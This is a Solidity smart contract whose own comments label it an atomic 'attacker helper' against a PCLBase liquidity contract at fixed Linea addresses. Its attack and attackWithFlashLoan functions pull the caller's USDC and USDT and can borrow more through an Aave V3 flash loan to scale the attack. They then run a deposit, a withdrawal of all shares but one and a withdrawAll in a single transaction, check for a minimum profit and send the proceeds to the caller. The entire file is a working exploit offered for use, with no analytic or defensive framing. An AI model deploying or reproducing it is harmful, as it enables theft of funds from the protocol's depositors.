// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
}

interface IPCLBaseLike {
    function depositPair(uint256 amount0Desired, uint256 amount1Desired, bool compound) external;
    function withdrawPair(uint256 burnAmount, bool compound, uint256 min0, uint256 min1)
        external
        returns (uint256, uint256);
    function withdrawAll() external returns (uint256);
    function balanceOf(address account, uint256 id) external view returns (uint256);
}

interface IAavePoolLike {
    function flashLoan(
        address receiverAddress,
        address[] calldata assets,
        uint256[] calldata amounts,
        uint256[] calldata interestRateModes,
        address onBehalfOf,
        bytes calldata params,
        uint16 referralCode
    ) external;
}

/// @notice Atomic EX-53 attacker helper with optional Aave V3 Linea flashloan scaling.
/// @dev Receives USDC + USDT from msg.sender via transferFrom (requires prior approve),
///      optionally borrows additional USDC/USDT from Aave V3 pool 0xc47b...a8Ac (fee 0.05%),
///      executes PCLBase depositPair -> withdrawPair(shares-1) -> withdrawAll atomically,
///      enforces minProfit (against OWN capital only), repays Aave + premium, and returns all
///      output tokens to msg.sender. ERC-1155 receiver hooks required for PCL ID1 shares.
contract EX53ClipSweepHelper {
    address public constant USDC = 0x176211869cA2b568f2A7D4EE941E073a821EE1ff;
    address public constant USDT = 0xA219439258ca9da29E9Cc4cE5596924745e12B93;
    address public constant PCL = 0x7811D7B33747F854cf918b9b64Ee4531944467C0;
    address public constant AAVE_POOL = 0xc47b8C00b0f69a36fa203Ffeac0334874574a8Ac;

    event Swept(address indexed caller, uint256 a0, uint256 a1, uint256 out0, uint256 out1);

    function onERC1155Received(address, address, uint256, uint256, bytes calldata) external pure returns (bytes4) {
        return 0xf23a6e61;
    }

    function onERC1155BatchReceived(address, address, uint256[] calldata, uint256[] calldata, bytes calldata)
        external
        pure
        returns (bytes4)
    {
        return 0xbc197c81;
    }

    function supportsInterface(bytes4 interfaceId) external pure returns (bool) {
        return interfaceId == 0x01ffc9a7 || interfaceId == 0x4e2312e0;
    }

    function _run(uint256 a0, uint256 a1) internal {
        require(IERC20Like(USDC).approve(PCL, type(uint256).max), "USDC approve failed");
        require(IERC20Like(USDT).approve(PCL, type(uint256).max), "USDT approve failed");
        IPCLBaseLike(PCL).depositPair(a0, a1, true);
        uint256 shares = IPCLBaseLike(PCL).balanceOf(address(this), 1);
        require(shares > 1, "no ID1 shares minted");
        IPCLBaseLike(PCL).withdrawPair(shares - 1, true, 0, 0);
        IPCLBaseLike(PCL).withdrawAll();
    }

    function _finish(uint256 own0, uint256 own1, uint256 minProfit) internal {
        uint256 out0 = IERC20Like(USDC).balanceOf(address(this));
        uint256 out1 = IERC20Like(USDT).balanceOf(address(this));
        require(out0 + out1 >= own0 + own1 + minProfit, "profit below minProfit");
        if (out0 > 0) require(IERC20Like(USDC).transfer(msg.sender, out0), "USDC transfer failed");
        if (out1 > 0) require(IERC20Like(USDT).transfer(msg.sender, out1), "USDT transfer failed");
        emit Swept(msg.sender, own0, own1, out0, out1);
    }

    /// @notice No-flashloan atomic attack using only msg.sender's USDC+USDT.
    function attack(uint256 a0, uint256 a1, uint256 minProfit) external returns (uint256 out0, uint256 out1) {
        require(a0 > 0 && a1 > 0, "amounts required");
        require(IERC20Like(USDC).balanceOf(address(this)) == 0, "helper USDC not empty");
        require(IERC20Like(USDT).balanceOf(address(this)) == 0, "helper USDT not empty");
        require(IERC20Like(USDC).transferFrom(msg.sender, address(this), a0), "USDC pull failed");
        require(IERC20Like(USDT).transferFrom(msg.sender, address(this), a1), "USDT pull failed");
        _run(a0, a1);
        out0 = IERC20Like(USDC).balanceOf(address(this));
        out1 = IERC20Like(USDT).balanceOf(address(this));
        _finish(a0, a1, minProfit);
    }

    /// @notice Atomic attack using own USDC+USDT plus Aave V3 Linea flashloan of extra USDC+USDT.
    function attackWithFlashLoan(
        uint256 own0,
        uint256 own1,
        uint256 borrow0,
        uint256 borrow1,
        uint256 minProfit
    ) external returns (uint256 out0, uint256 out1) {
        require(own0 > 0 && own1 > 0, "own amounts required");
        require(IERC20Like(USDC).balanceOf(address(this)) == 0, "helper USDC not empty");
        require(IERC20Like(USDT).balanceOf(address(this)) == 0, "helper USDT not empty");
        require(IERC20Like(USDC).transferFrom(msg.sender, address(this), own0), "USDC pull failed");
        require(IERC20Like(USDT).transferFrom(msg.sender, address(this), own1), "USDT pull failed");
        if (borrow0 > 0 || borrow1 > 0) {
            address[] memory assets = new address[](2);
            assets[0] = USDC;
            assets[1] = USDT;
            uint256[] memory amounts = new uint256[](2);
            amounts[0] = borrow0;
            amounts[1] = borrow1;
            uint256[] memory modes = new uint256[](2);
            IAavePoolLike(AAVE_POOL).flashLoan(address(this), assets, amounts, modes, address(this), "", 0);
        } else {
            _run(own0, own1);
        }
        out0 = IERC20Like(USDC).balanceOf(address(this));
        out1 = IERC20Like(USDT).balanceOf(address(this));
        _finish(own0, own1, minProfit);
    }

    function executeOperation(
        address[] calldata assets,
        uint256[] calldata amounts,
        uint256[] calldata premiums,
        address initiator,
        bytes calldata
    ) external returns (bool) {
        require(msg.sender == AAVE_POOL, "not Aave pool");
        require(initiator == address(this), "bad initiator");
        require(assets.length == 2 && assets[0] == USDC && assets[1] == USDT, "bad assets");
        _run(IERC20Like(USDC).balanceOf(address(this)), IERC20Like(USDT).balanceOf(address(this)));
        require(IERC20Like(USDC).approve(AAVE_POOL, amounts[0] + premiums[0]), "repay approve USDC");
        require(IERC20Like(USDT).approve(AAVE_POOL, amounts[1] + premiums[1]), "repay approve USDT");
        return true;
    }
}
